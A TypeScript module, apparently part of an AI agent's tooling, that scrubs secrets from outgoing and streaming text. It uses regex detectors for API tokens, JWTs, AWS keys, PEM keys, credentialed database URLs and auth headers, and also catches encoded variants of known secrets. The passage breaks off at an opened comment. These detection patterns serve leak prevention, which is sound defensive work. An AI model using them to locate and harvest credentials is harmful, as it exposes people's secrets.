// Firm reason: 6 (Approved packages/agent TypeScript Effect v4 module — outbound & streaming secret scrubbing + RAM nonce secret vault #14391, #14906)
/**
 * Outbound & Streaming Secret Scrubbing + RAM-Only Nonce Secret Vault
 * (`SPLIT_INFERENCE_EXECUTION_SPEC.md` §5.5, #14391, #14906).
 *
 * Consolidates:
 * 1. Interval-merged secret redaction (`maskSecretOccurrences` / `_mask_occurrences`) preventing
 *    partial-match tail leaks across overlapping regex and exact-secret spans.
 * 2. Stateful chunk-boundary streaming redaction (`StreamingSecretScrubber` &
 *    `createStreamingSecretMask`) holding back a bounded overlap window (`maxSecretLen - 1` /
 *    `overlapChars`) across arbitrary 1-byte UTF-8 and string chunk splits while flushing safely
 *    at whitespace/newline boundaries when no partial secret construct is active.
 * 3. Base64 (padded, unpadded, trailing-newline, line-wrapped), Base64url, Hex, and URL-encoded
 *    variant scrubbing for registered exact credentials, plus 2-pass `KEY=VALUE` (`len >= 12`)
 *    learned-token scrubbing and `isCodeExpressionLikeSecret` false-positive filtering.
 * 4. RAM-only cryptographic session-nonce secret vault (`SecretVault` & `SessionNonceSecretVault`,
 *    zero disk persistence, buffer zeroing on `dispose()`) with single-pass JSON-AST rehydration
 *    (`restoreSecretsSinglePass`) and fail-closed host/command boundary authorization.
 */
import crypto from "node:crypto"
import { StringDecoder } from "node:string_decoder"
import { isSensitiveEnvKey } from "./secretScrub.ts"

export interface ScrubResult {
  readonly text: string
  readonly redactedCount: number
}

export interface SecretInterval {
  readonly start: number
  readonly end: number
  readonly replacement: string
  /** Optional start of surrounding syntax prefix (e.g. `Authorization: `) that must not be split from `[start, end)`. */
  readonly guardStart?: number | undefined
}

export type RegisteredSecretsInput =
  | ReadonlyArray<string>
  | Readonly<Record<string, string | undefined>>

export interface ScrubTextOptions {
  /** Exact secret strings (or `{ NAME: value }` map) to scrub alongside built-in patterns. */
  readonly secrets?: RegisteredSecretsInput | undefined
  /** Optional active vault whose registered secrets are replaced with deterministic session placeholders. */
  readonly vault?: SecretVault | undefined
  /** Enable built-in provider/PEM/JWT/header/assignment regex detectors (default: `true`). */
  readonly includeBuiltinPatterns?: boolean | undefined
  /** Enable 2-pass `KEY=VALUE` (`len >= 12`) learned-token scrubbing (default: `true`). */
  readonly learnKeyValueTokens?: boolean | undefined
  /** Include Base64, Base64url, Hex, and URL-encoded variants of exact secrets (default: `true`). */
  readonly detectEncodedSecrets?: boolean | undefined
  /** Replacement string used for raw/encoded exact secrets when no vault is provided (default: `"[REDACTED]"`). */
  readonly replacement?: string | undefined
  /** Minimum length of an exact secret to register (default: `6`). */
  readonly minSecretLength?: number | undefined
}

export interface StreamingSecretScrubberOptions extends ScrubTextOptions {
  /**
   * Minimum trailing overlap window held back when no safe whitespace cut applies (default: `256`).
   * Automatically expands to at least `maxRegisteredVariantLength - 1`.
   */
  readonly overlapChars?: number | undefined
  /** Alias for `overlapChars` (char/byte window budget). */
  readonly overlapBytes?: number | undefined
  /**
   * Flush immediately at safe whitespace/newline boundaries when no partial multi-token secret
   * construct or registered-secret prefix is active in the prefix (default: `true`).
   */
  readonly flushAtWhitespace?: boolean | undefined
}

export interface StreamingSecretMask {
  readonly push: (chunk: string | Uint8Array) => string
  readonly flush: () => string
  readonly reset: () => void
  readonly getRedactedCount: () => number
  readonly getLearnedTokenCount: () => number
}

const CUSTOM_INSPECT_SYMBOL = Symbol.for("nodejs.util.inspect.custom")

const PLACEHOLDER_LITERAL_SET: ReadonlySet<string> = new Set([
  "redacted",
  "[redacted]",
  "<redacted>",
  "[redacted_pem_key]",
  "[redacted_aws_key]",
  "[redacted_passkey]",
  "null",
  "undefined",
  "true",
  "false",
  "none",
  "nil",
  "changeme",
  "change_me",
  "your_api_key",
  "your_api_key_here",
  "your-api-key",
  "your-api-key-here",
  "replace_me",
  "placeholder",
  "example",
  "todo",
  "xxx",
  "xxxx"
])

const KNOWN_SECRET_TOKEN_PREFIX_RE =
  /^(?:eyJ|sp1\.|oa_mcp1\.|oa_vault1\.|oa_vault2\.|oa_bap1\.|oa_sess_|oa_at_|oa_rt_|oa-sec-ref:|sk-|sk_|github_pat_|gh[pousr]_|xox[bpoas]-|nsec1|whsec_|ops_|gsk_|AKIA[0-9A-Z]|pfct_|AIza|hf_|re_|prod:)/

const SHELL_OR_TEMPLATE_VAR_RE =
  /^(?:\$(?:\{[A-Za-z_][A-Za-z0-9_.:?+-]*\}|[A-Za-z_][A-Za-z0-9_]*)|%[A-Za-z_][A-Za-z0-9_]*%|\{\{[\s\S]{1,120}\}\})$/

const CALL_EXPRESSION_RE = /^[A-Za-z_$][A-Za-z0-9_$.?:]*\([\s\S]*\)$/

const ENV_ACCESS_CHAIN_RE =
  /^(?:process\.env|import\.meta\.env|os\.environ|Deno\.env|Bun\.env|ENV|System\.getenv|std::env)(?:\b|[.[\]:A-Za-z0-9_"'-]+)$/

const DOTTED_CODE_IDENTIFIER_RE =
  /^[a-z_$][A-Za-z0-9_$]{0,23}(?:\??\.[A-Za-z_$][A-Za-z0-9_$]{0,23})+$/

/**
 * VT Code / hermes-agent false-positive guard: identifies code expressions (`foo.bar()`,
 * `${VAR}`, `$VAR`, `process.env.KEY`, dotted identifier paths like `config.auth.token`)
 * and placeholder literals so they are never misclassified as literal credentials or JWTs.
 */
export function isCodeExpressionLikeSecret(candidate: string): boolean {
  const trimmed = candidate.trim()
  if (trimmed.length === 0) return true
  const unquoted =
    (trimmed.startsWith('"') && trimmed.endsWith('"') && trimmed.length >= 2) ||
    (trimmed.startsWith("'") && trimmed.endsWith("'") && trimmed.length >= 2) ||
    (trimmed.startsWith("`") && trimmed.endsWith("`") && trimmed.length >= 2)
      ? trimmed.slice(1, -1).trim()
      : trimmed
  if (unquoted.length === 0) return true

  const lower = unquoted.toLowerCase()
  if (PLACEHOLDER_LITERAL_SET.has(lower)) return true
  if (unquoted.startsWith("[REDACTED") && unquoted.endsWith("]")) return true
  if (/^⟦secret:[^⟦⟧\r\n]+⟧$/.test(unquoted)) return true
  if (/^<SECRET:[^<>\r\n]+>$/.test(unquoted)) return true

  if (KNOWN_SECRET_TOKEN_PREFIX_RE.test(unquoted)) {
    return false
  }

  if (SHELL_OR_TEMPLATE_VAR_RE.test(unquoted)) return true
  if (CALL_EXPRESSION_RE.test(unquoted)) return true
  if (ENV_ACCESS_CHAIN_RE.test(unquoted)) return true
  if (unquoted.includes("=>") || unquoted.includes("?.")) return true

  if (unquoted.length < 64 && DOTTED_CODE_IDENTIFIER_RE.test(unquoted)) {
    return true
  }

  return false
}

function replacementPriority(replacement: string): number {
  if (replacement.startsWith("⟦secret:") || replacement.startsWith("<SECRET:")) return 3
  if (
    replacement === "[REDACTED_PEM_KEY]" ||
    replacement === "[REDACTED_AWS_KEY]" ||
    replacement === "[REDACTED_PASSKEY]"
  ) {
    return 2
  }
  if (replacement !== "[REDACTED]") return 1
  return 0
}

/**
 * Sort and merge overlapping `[start, end)` secret intervals so partial prefix matches
 * never split a longer overlapping secret and leak its suffix.
 */
export function mergeSecretIntervals(
  intervals: ReadonlyArray<SecretInterval>
): ReadonlyArray<SecretInterval> {
  const valid: Array<SecretInterval> = []
  for (const item of intervals) {
    if (item.end > item.start && item.start >= 0) {
      valid.push(item)
    }
  }
  if (valid.length <= 1) return valid

  valid.sort((a, b) => {
    if (a.start !== b.start) return a.start - b.start
    const lenDiff = b.end - b.start - (a.end - a.start)
    if (lenDiff !== 0) return lenDiff
    return replacementPriority(b.replacement) - replacementPriority(a.replacement)
  })

  const merged: Array<SecretInterval> = [valid[0]!]
  for (let i = 1; i < valid.length; i += 1) {
    const next = valid[i]!
    const cur = merged[merged.length - 1]!
    if (next.start < cur.end) {
      const winnerReplacement =
        replacementPriority(next.replacement) > replacementPriority(cur.replacement)
          ? next.replacement
          : cur.replacement
      const curGuard = cur.guardStart ?? cur.start
      const nextGuard = next.guardStart ?? next.start
      merged[merged.length - 1] = {
        start: cur.start,
        end: Math.max(cur.end, next.end),
        replacement: winnerReplacement,
        guardStart: Math.min(curGuard, nextGuard)
      }
    } else {
      merged.push(next)
    }
  }
  return merged
}

/**
 * Interval-merged occurrence masker (`_mask_occurrences` in OpenHands / AWS Kiro).
 * Preserves the exact input string reference when zero intervals apply.
 */
export function maskSecretOccurrences(
  text: string,
  intervals: ReadonlyArray<SecretInterval>
): ScrubResult {
  if (!text || text.length === 0 || intervals.length === 0) {
    return { text, redactedCount: 0 }
  }
  const merged = mergeSecretIntervals(intervals)
  if (merged.length === 0) {
    return { text, redactedCount: 0 }
  }
  const parts: Array<string> = []
  let cursor = 0
  for (const span of merged) {
    const clampedStart = Math.max(cursor, Math.min(text.length, span.start))
    const clampedEnd = Math.max(clampedStart, Math.min(text.length, span.end))
    if (clampedEnd <= clampedStart) continue
    if (clampedStart > cursor) {
      parts.push(text.slice(cursor, clampedStart))
    }
    parts.push(span.replacement)
    cursor = clampedEnd
  }
  if (cursor < text.length) {
    parts.push(text.slice(cursor))
  }
  return {
    text: parts.join(""),
    redactedCount: merged.length
  }
}

export const _mask_occurrences = maskSecretOccurrences

interface ExactVariantEntry {
  readonly needle: string
  readonly needleLower: string
  readonly caseInsensitive: boolean
  readonly replacement: string
}

function wrapLinesEvery(input: string, width: number): string {
  if (input.length <= width) return input
  const chunks: Array<string> = []
  for (let i = 0; i < input.length; i += width) {
    chunks.push(input.slice(i, i + width))
  }
  return chunks.join("\n")
}

function fullPercentEncode(buf: Buffer, upper: boolean): string {
  let out = ""
  for (let i = 0; i < buf.length; i += 1) {
    const hex = buf[i]!.toString(16).padStart(2, "0")
    out += `%${upper ? hex.toUpperCase() : hex.toLowerCase()}`
  }
  return out
}

function deriveExactVariantEntries(
  secret: string,
  replacement: string,
  detectEncoded: boolean,
  minLen: number
): ReadonlyArray<ExactVariantEntry> {
  if (secret.length < minLen || isCodeExpressionLikeSecret(secret)) {
    return []
  }

  const seen = new Map<string, ExactVariantEntry>()
  const addVariant = (needle: string, caseInsensitive: boolean, minVariantLen: number): void => {
    if (needle.length < minVariantLen) return
    const dedupeKey = `${caseInsensitive ? "i" : "s"}:${caseInsensitive ? needle.toLowerCase() : needle}`
    const existing = seen.get(dedupeKey)
    if (!existing || replacementPriority(replacement) > replacementPriority(existing.replacement)) {
      seen.set(dedupeKey, {
        needle,
        needleLower: needle.toLowerCase(),
        caseInsensitive,
        replacement
      })
    }
  }

  addVariant(secret, false, minLen)

  if (detectEncoded) {
    const rawBuf = Buffer.from(secret, "utf8")
    const b64 = rawBuf.toString("base64")
    const b64NoPad = b64.replace(/=+$/, "")
    addVariant(b64, false, 8)
    addVariant(b64NoPad, false, 8)
    if (b64.length > 64) {
      addVariant(wrapLinesEvery(b64, 64), false, 16)
    }
    if (b64.length > 76) {
      addVariant(wrapLinesEvery(b64, 76), false, 16)
    }

    // `echo $SECRET | base64` appends a trailing `\n` (or `\r\n`) before encoding
    for (const suffix of ["\n", "\r\n"]) {
      const nlBuf = Buffer.from(`${secret}${suffix}`, "utf8")
      const nlB64 = nlBuf.toString("base64")
      const nlB64NoPad = nlB64.replace(/=+$/, "")
      addVariant(nlB64, false, 8)
      addVariant(nlB64NoPad, false, 8)
      if (nlB64.length > 64) {
        addVariant(wrapLinesEvery(nlB64, 64), false, 16)
      }
      if (nlB64.length > 76) {
        addVariant(wrapLinesEvery(nlB64, 76), false, 16)
      }
    }

    // Shared 3-byte-aligned Base64 prefix catches arbitrary trailing suffixes after secret
    if (rawBuf.length >= 9) {
      const alignedBytes = Math.floor(rawBuf.length / 3) * 3
      const alignedPrefix = rawBuf.subarray(0, alignedBytes).toString("base64")
      addVariant(alignedPrefix, false, 12)
    }

    const b64Url = rawBuf.toString("base64url")
    addVariant(b64Url, false, 8)

    const hex = rawBuf.toString("hex")
    addVariant(hex, true, 12)

    const uriEncoded = encodeURIComponent(secret)
    if (uriEncoded !== secret) {
      addVariant(uriEncoded, false, minLen)
      const uriLowerHex = uriEncoded.replace(/%[0-9A-F]{2}/g, (m) => m.toLowerCase())
      addVariant(uriLowerHex, false, minLen)
    }
    const pctUpper = fullPercentEncode(rawBuf, true)
    const pctLower = fullPercentEncode(rawBuf, false)
    addVariant(pctUpper, false, 12)
    addVariant(pctLower, false, 12)
  }

  return [...seen.values()]
}

class ExactVariantIndex {
  private readonly entries: Array<ExactVariantEntry> = []
  private readonly seenKeys = new Set<string>()
  private readonly prefixSet = new Set<string>()
  private readonly longEntries: Array<ExactVariantEntry> = []
  private maxLen = 0

  addSecret(
    secret: string,
    replacement: string,
    detectEncoded: boolean,
    minLen: number
  ): boolean {
    const derived = deriveExactVariantEntries(secret, replacement, detectEncoded, minLen)
    let added = false
    for (const entry of derived) {
      const key = `${entry.caseInsensitive ? "i" : "s"}:${entry.caseInsensitive ? entry.needleLower : entry.needle}:${entry.replacement}`
      if (this.seenKeys.has(key)) continue
      this.seenKeys.add(key)
      this.entries.push(entry)
      added = true
      if (entry.needle.length > this.maxLen) {
        this.maxLen = entry.needle.length
      }
      if (entry.needle.length <= 512) {
        const src = entry.caseInsensitive ? entry.needleLower : entry.needle
        for (let len = 1; len < src.length; len += 1) {
          this.prefixSet.add(src.slice(0, len))
        }
      } else {
        this.longEntries.push(entry)
      }
    }
    return added
  }

  getMaxVariantLength(): number {
    return this.maxLen
  }

  isEmpty(): boolean {
    return this.entries.length === 0
  }

  findIntervals(text: string): Array<SecretInterval> {
    if (this.entries.length === 0 || text.length === 0) return []
    const intervals: Array<SecretInterval> = []
    let lowerCache: string | undefined
    const getLower = (): string => {
      if (lowerCache === undefined) {
        lowerCache = text.toLowerCase()
      }
      return lowerCache
    }

    for (const entry of this.entries) {
      const hay = entry.caseInsensitive ? getLower() : text
      const needle = entry.caseInsensitive ? entry.needleLower : entry.needle
      if (needle.length === 0 || hay.length < needle.length) continue
      let pos = hay.indexOf(needle, 0)
      while (pos !== -1) {
        intervals.push({
          start: pos,
          end: pos + needle.length,
          replacement: entry.replacement
        })
        pos = hay.indexOf(needle, pos + 1)
      }
    }
    return intervals
  }

  hasStrictPrefixAtTail(candidatePrefix: string): boolean {
    if (this.entries.length === 0 || candidatePrefix.length === 0) return false
    const maxCheck = Math.min(candidatePrefix.length, this.maxLen - 1)
    if (maxCheck <= 0) return false

    const shortLimit = Math.min(maxCheck, 511)
    if (this.prefixSet.size > 0 && shortLimit > 0) {
      const tail = candidatePrefix.slice(candidatePrefix.length - shortLimit)
      const tailLower = tail.toLowerCase()
      for (let i = 0; i < tail.length; i += 1) {
        if (this.prefixSet.has(tail.slice(i)) || this.prefixSet.has(tailLower.slice(i))) {
          return true
        }
      }
    }

    for (const longEntry of this.longEntries) {
      const limit = Math.min(candidatePrefix.length, longEntry.needle.length - 1)
      for (let len = 1; len <= limit; len += 1) {
        const suffix = candidatePrefix.slice(candidatePrefix.length - len)
        if (longEntry.caseInsensitive) {
          if (longEntry.needleLower.startsWith(suffix.toLowerCase())) return true
        } else if (longEntry.needle.startsWith(suffix)) {
          return true
        }
      }
    }
    return false
  }
}

const KEY_VALUE_LEARN_RE =
  /\b([A-Za-z_][A-Za-z0-9_]{1,95})\s*[:=]\s*(?:"([^"\r\n]{12,512})"|'([^'\r\n]{12,512})'|([^\s"'`;,\r\n}&|)]{12,512}))/g

function isLearnableSecretKeyName(key: string): boolean {
  if (isSensitiveEnvKey(key)) return true
  return /(?:TOKEN|API_KEY|APIKEY|SECRET|PASSWORD|PASSWD|PRIVATE_KEY|ACCESS_KEY|CLIENT_SECRET|SIGNING_KEY|PASSKEY|CREDENTIAL|BEARER)/i.test(
    key
  )
}

function learnKeyValueTokensIntoIndex(
  text: string,
  requireTerminatedAtEnd: boolean,
  index: ExactVariantIndex,
  replacement: string,
  detectEncoded: boolean
): number {
  let learned = 0
  KEY_VALUE_LEARN_RE.lastIndex = 0
  let match = KEY_VALUE_LEARN_RE.exec(text)
  while (match !== null) {
    const fullEnd = match.index + match[0]!.length
    if (requireTerminatedAtEnd && fullEnd >= text.length) {
      // Unquoted value touches buffer end — wait for delimiter or flush() before learning
      const wasQuoted = match[2] !== undefined || match[3] !== undefined
      if (!wasQuoted) {
        match = KEY_VALUE_LEARN_RE.exec(text)
        continue
      }
    }
    const key = match[1] ?? ""
    const rawValue = (match[2] ?? match[3] ?? match[4] ?? "").trim()
    if (
      rawValue.length >= 12 &&
      isLearnableSecretKeyName(key) &&
      !isCodeExpressionLikeSecret(rawValue)
    ) {
      if (index.addSecret(rawValue, replacement, detectEncoded, 12)) {
        learned += 1
      }
    }
    match = KEY_VALUE_LEARN_RE.exec(text)
  }
  return learned
}

const PEM_COMPLETE_RE =
  /-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----(?:\\r?\\n|[\s\S])*?-----END [A-Z0-9 ]*PRIVATE KEY-----/gi
const PEM_TRUNCATED_RE =
  /-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----(?:\\r?\\n|[A-Za-z0-9+/=\s:-])*/gi
const DB_CONN_URL_RE =
  /\b((?:postgres(?:ql)?|mysql|mongodb(?:\+srv)?|rediss?):\/\/)([^\s/@"'`]*:[^\s@"'`]+)(@)/gi
const AUTH_HEADER_RE = /(authorization\s*:\s*)([^\r\n",}]+)/gi
const COOKIE_HEADER_RE = /((?:set-)?cookie\s*:\s*)([^\r\n",}]+)/gi
const BEARER_TOKEN_RE = /(bearer\s+)([A-Za-z0-9._~+/=-]{4,})/gi
const PREFIXED_PROVIDER_TOKEN_RE =
  /(?<![A-Za-z0-9_])(?:sk-(?:live|proj|ant|or|test|svcacct)-|sk-[A-Za-z0-9]|sk_(?:live|test)_|github_pat_|gh[pousr]_|xox[bpoas]-|nsec1|oa_sess_|oa_at_|oa_rt_|oa_mcp1\.|oa_vault1\.|oa_vault2\.|oa_bap1\.|whsec_|ops_|gsk_)[A-Za-z0-9._~+/=-]{6,}/gi
const SP1_TOKEN_RE = /(?<![A-Za-z0-9_])sp1\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{6,}/g
const OA_SEC_REF_RE = /(?<![A-Za-z0-9_-])oa-sec-ref:[A-Za-z0-9._~+/=:-]{4,}/gi
const GOOGLE_AI_KEY_RE = /(?<![A-Za-z0-9_])AIza[0-9A-Za-z_-]{35}(?![A-Za-z0-9_-])/g
const CONVEX_PROD_KEY_RE = /(?<![A-Za-z0-9_])prod:[A-Za-z0-9_-]+\|[A-Za-z0-9+/=_-]{4,}/g
const HF_TOKEN_RE =
  /(?<![A-Za-z0-9_])hf_(?:[A-Za-z0-9]{10,}|(?=[A-Za-z0-9_-]*[0-9A-Z])[A-Za-z0-9_-]{8,})/g
const RESEND_KEY_RE = /(?<![A-Za-z0-9_])re_(?=[A-Za-z0-9_-]*[0-9A-Z])[A-Za-z0-9_-]{10,}/g
const JWT_TOKEN_RE =
  /(?<![A-Za-z0-9_])eyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{4,}/g
const AWS_ACCESS_KEY_RE = /(?<![A-Z0-9])AKIA[0-9A-Z]{16}(?![A-Z0-9])/g
const PFCT_PASSKEY_RE = /\bpfct_[A-Za-z0-9._~+=-]{6,}/gi

const ENV_KV_ASSIGNMENT_RE =
  /(\b(?:[A-Z0-9_]*?(?:token|api_key|apikey|secret|password|passwd|cookie|private_key|secret_key|access_key|auth_token|api_token|client_secret|signing_key))\s*=\s*)(?:"([^"\r\n]+)"|'([^'\r\n]+)'|([^\s&"';,\r\n]+))/gi

const EXTRA_COLON_ASSIGNMENT_RE =
  /(\b(?:[A-Z0-9_]*?(?:PRIVATE_KEY|SECRET_KEY|ACCESS_KEY|AUTH_TOKEN|API_TOKEN|CLIENT_SECRET|SIGNING_KEY))\s*:\s*)(?:"([^"\r\n]{6,})"|'([^'\r\n]{6,})'|([^\s"'`;,\r\n]{6,}))/gi

const JSON_SECRET_FIELD_RE =
  /("(?:token|secret|apiKey|api_key|password|cookie|authorization|accessToken|refreshToken)"\s*:\s*")((?:\\.|[^"\\])*)(")/gi

function collectRegexMatchIntervals(
  scanText: string,
  leftOffset: number,
  re: RegExp,
  extract: (match: RegExpExecArray) => {
    readonly start: number
    readonly end: number
    readonly replacement: string
    readonly candidateValue?: string | undefined
  } | null,
  out: Array<SecretInterval>
): void {
  re.lastIndex = 0
  let m = re.exec(scanText)
  while (m !== null) {
    const info = extract(m)
    if (info !== null) {
      if (
        info.candidateValue === undefined ||
        !isCodeExpressionLikeSecret(info.candidateValue)
      ) {
        const adjStart = info.start - leftOffset
        const adjEnd = info.end - leftOffset
        const adjGuardStart = Math.max(0, m.index - leftOffset)
        if (adjEnd > 0 && adjEnd > adjStart) {
          out.push({
            start: Math.max(0, adjStart),
            end: adjEnd,
            replacement: info.replacement,
            guardStart: Math.min(Math.max(0, adjStart), adjGuardStart)
          })
        }
      }
    }
    if (m[0]!.length === 0) {
      re.lastIndex += 1
    }
    m = re.exec(scanText)
  }
}

function findBuiltinRegexSecretIntervals(
  targetText: string,
  leftContext = ""
): Array<SecretInterval> {
  if (targetText.length === 0) return []
  const scanText = leftContext.length > 0 ? `${leftContext}${targetText}` : targetText
  const offset = leftContext.length
  const out: Array<SecretInterval> = []

  const wholeSpan =
    (replacement: string, checkCodeExpr = false) =>
    (m: RegExpExecArray) => ({
      start: m.index,
      end: m.index + m[0]!.length,
      replacement,
      ...(checkCodeExpr ? { candidateValue: m[0]! } : {})
    })

  // 1. PEM private keys (complete blocks + truncated tails; interval merger coalesces them cleanly)
  collectRegexMatchIntervals(scanText, offset, PEM_COMPLETE_RE, wholeSpan("[REDACTED_PEM_KEY]"), out)
  collectRegexMatchIntervals(
    scanText,
    offset,
    PEM_TRUNCATED_RE,
    wholeSpan("[REDACTED_PEM_KEY]"),
    out
  )

  // 2. Database connection URLs (`scheme://user:pass@host` -> redact `user:pass`)
  collectRegexMatchIntervals(
    scanText,
    offset,
    DB_CONN_URL_RE,
    (m) => {
      const prefix = m[1] ?? ""
      const creds = m[2] ?? ""
      return {
        start: m.index + prefix.length,
        end: m.index + prefix.length + creds.length,
        replacement: "[REDACTED]",
        candidateValue: creds
      }
    },
    out
  )

  // 3. Authorization / Cookie / Set-Cookie headers
  for (const headerRe of [AUTH_HEADER_RE, COOKIE_HEADER_RE]) {
    collectRegexMatchIntervals(
      scanText,
      offset,
      headerRe,
      (m) => {
        const prefix = m[1] ?? ""
        const val = m[2] ?? ""
        return {
          start: m.index + prefix.length,
          end: m.index + prefix.length + val.length,
          replacement: "[REDACTED]",
          candidateValue: val
        }
      },
      out
    )
  }

  // 4. Bearer tokens
  collectRegexMatchIntervals(
    scanText,
    offset,
    BEARER_TOKEN_RE,
    (m) => {
      const prefix = m[1] ?? ""
      const tok = m[2] ?? ""
      return {
        start: m.index + prefix.length,
        end: m.index + prefix.length + tok.length,
        replacement: "[REDACTED]",
        candidateValue: tok
      }
    },
    out
  )

  // 5. Prefixed provider, OpenAgents, AWS, passkey, and JWT tokens
  for (const tokenRe of [
    PREFIXED_PROVIDER_TOKEN_RE,
    SP1_TOKEN_RE,
    OA_SEC_REF_RE,
    GOOGLE_AI_KEY_RE,
    CONVEX_PROD_KEY_RE,
    HF_TOKEN_RE,
    RESEND_KEY_RE
  ]) {
    collectRegexMatchIntervals(scanText, offset, tokenRe, wholeSpan("[REDACTED]"), out)
  }
  collectRegexMatchIntervals(scanText, offset, JWT_TOKEN_RE, wholeSpan("[REDACTED]", true), out)
  collectRegexMatchIntervals(
    scanText,
    offset,
    AWS_ACCESS_KEY_RE,
    wholeSpan("[REDACTED_AWS_KEY]"),
    out
  )
  collectRegexMatchIntervals(
    scanText,
    offset,
    PFCT_PASSKEY_RE,
    wholeSpan("[REDACTED_PASSKEY]"),
    out
  )

  // 6. Env / KV secret assignments (`KEY=VALUE` and `KEY: VALUE` with optional quotes preserved)
  for (const kvRe of [ENV_KV_ASSIGNMENT_RE, EXTRA_COLON_ASSIGNMENT_RE]) {
    collectRegexMatchIntervals(
      scanText,
      offset,
      kvRe,
      (m) => {
        const prefix = m[1] ?? ""
        const dq = m[2]
        const sq = m[3]
        const bare = m[4]
        if (dq !== undefined) {
          return {
            start: m.index + prefix.length + 1,
            end: m.index + prefix.length + 1 + dq.length,
            replacement: "[REDACTED]",
            candidateValue: dq
          }
        }
        if (sq !== undefined) {
          return {
            start: m.index + prefix.length + 1,
            end: m.index + prefix.length + 1 + sq.length,
            replacement: "[REDACTED]",
            candidateValue: sq
          }
        }
        const val = bare ?? ""
        return {
          start: m.index + prefix.length,
          end: m.index + prefix.length + val.length,
          replacement: "[REDACTED]",
          candidateValue: val
        }
      },
      out
    )
  }

  // 7. JSON secret fields (`"token": "..."` -> redact inner string value)
  collectRegexMatchIntervals(
    scanText,
    offset,
    JSON_SECRET_FIELD_RE,
    (m) => {
      const prefix = m[1] ?? ""
      const val = m[2] ?? ""
      if (val.length === 0) {
        return {
          start: m.index + prefix.length,
          end: m.index + prefix.length,
          replacement: "[REDACTED]"
        }
      }
      return {
        start: m.index + prefix.length,
        end: m.index + prefix.length + val.length,
        replacement: "[REDACTED]",
        candidateValue: val
      }
    },
    out
  )

  return out
}

function populateIndexFromSecretsInput(
  index: ExactVariantIndex,
  secrets: RegisteredSecretsInput | undefined,
  vault: SecretVault | undefined,
  defaultReplacement: string,
  detectEncoded: boolean,
  minLen: number
): void {
  if (vault && !vault.isDisposed()) {
    for (const entry of vault.getScrubEntries()) {
      index.addSecret(entry.secretValue, entry.placeholder, detectEncoded, minLen)
    }
  }
  if (!secrets) return
  if (Array.isArray(secrets)) {
    for (const item of secrets) {
      if (typeof item === "string" && item.length >= minLen) {
        index.addSecret(item, defaultReplacement, detectEncoded, minLen)
      }
    }
    return
  }
  const rec = secrets as Readonly<Record<string, string | undefined>>
  for (const val of Object.values(rec)) {
    if (typeof val === "string" && val.length >= minLen) {
      index.addSecret(val, defaultReplacement, detectEncoded, minLen)
    }
  }
}

/**
 * Unified single-pass / 2-pass interval-merged secret scrubber supporting:
 * - built-in provider, PEM, DB URL, header, Bearer, JWT, env, and JSON patterns,
 * - `isCodeExpressionLikeSecret` false-positive suppression,
 * - 2-pass `KEY=VALUE` (`len >= 12`) learned-token scrubbing (`hermes-agent`),
 * - Base64 / Base64url / Hex / URL-encoded scrubbing of registered credentials, and
 * - optional `SecretVault` session-nonce placeholder substitution.
 */
export function scrubSecretsWithIntervals(
  input: string,
  options: ScrubTextOptions = {}
): ScrubResult {
  if (!input || input.length === 0) {
    return { text: input, redactedCount: 0 }
  }
  const includeBuiltin = options.includeBuiltinPatterns !== false
  const learnKv = options.learnKeyValueTokens !== false
  const detectEncoded = options.detectEncodedSecrets !== false
  const defaultReplacement = options.replacement ?? "[REDACTED]"
  const minLen = Math.max(4, Math.floor(options.minSecretLength ?? 6))

  const exactIndex = new ExactVariantIndex()
  populateIndexFromSecretsInput(
    exactIndex,
    options.secrets,
    options.vault,
    defaultReplacement,
    detectEncoded,
    minLen
  )

  if (learnKv) {
    learnKeyValueTokensIntoIndex(input, false, exactIndex, defaultReplacement, detectEncoded)
  }

  const intervals: Array<SecretInterval> = []
  if (includeBuiltin) {
    intervals.push(...findBuiltinRegexSecretIntervals(input))
  }
  if (!exactIndex.isEmpty()) {
    intervals.push(...exactIndex.findIntervals(input))
  }

  return maskSecretOccurrences(input, intervals)
}

export const scrubSplitEgressText = (
  input: string,
  options?: ScrubTextOptions
): ScrubResult => scrubSecretsWithIntervals(input, options)

const OPEN_HEADER_TAIL_RE = /(?:authorization|(?:set-)?cookie)\s*(?::[^\r\n",}]*)?$/i
const OPEN_BEARER_TAIL_RE = /\bbearer\s+$/i
const OPEN_ENV_ASSIGN_TAIL_RE =
  /\b[A-Za-z0-9_]*(?:token|api_key|apikey|secret|password|passwd|cookie|private_key|secret_key|access_key|auth_token|api_token|client_secret|signing_key|passkey|credential)\s*(?:[:=]\s*(?:["'][^\r\n"']*)?)?$/i
const OPEN_JSON_SECRET_TAIL_RE =
  /"(?:token|secret|apiKey|api_key|password|cookie|authorization|accessToken|refreshToken)"\s*(?::\s*(?:"(?:\\.|[^"\\])*)?)?$/i
const PARTIAL_PEM_DASH_TAIL_RE = /-{1,5}(?:B(?:E(?:G(?:I(?:N(?: [A-Z0-9 ]*)?)?)?)?)?)?$/i

const MAX_EXTENDED_CONSTRUCT_HOLDBACK_CHARS = 16_384

function hasUnclosedPemBlock(text: string): boolean {
  const upper = text.toUpperCase()
  const lastBegin = upper.lastIndexOf("-----BEGIN ")
  if (lastBegin === -1) {
    return PARTIAL_PEM_DASH_TAIL_RE.test(text.slice(-32))
  }
  const afterBegin = upper.slice(lastBegin)
  if (!afterBegin.includes("PRIVATE KEY-----") && afterBegin.length < 80) {
    return true
  }
  if (!/-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----/.test(afterBegin)) {
    return false
  }
  const endMatch = /-----END [A-Z0-9 ]*PRIVATE KEY-----/.exec(afterBegin)
  return endMatch === null
}

function hasDanglingMultiTokenConstructAtTail(candidatePrefix: string): boolean {
  if (candidatePrefix.length === 0) return false
  if (
    candidatePrefix.length <= MAX_EXTENDED_CONSTRUCT_HOLDBACK_CHARS &&
    hasUnclosedPemBlock(candidatePrefix)
  ) {
    return true
  }
  const tailWindow =
    candidatePrefix.length > 1024 ? candidatePrefix.slice(-1024) : candidatePrefix
  if (OPEN_HEADER_TAIL_RE.test(tailWindow)) return true
  if (OPEN_BEARER_TAIL_RE.test(tailWindow)) return true
  if (OPEN_ENV_ASSIGN_TAIL_RE.test(tailWindow)) return true
  if (OPEN_JSON_SECRET_TAIL_RE.test(tailWindow)) return true
  return false
}

function isHighSurrogateCode(code: number): boolean {
  return code >= 0xd800 && code <= 0xdbff
}

/**
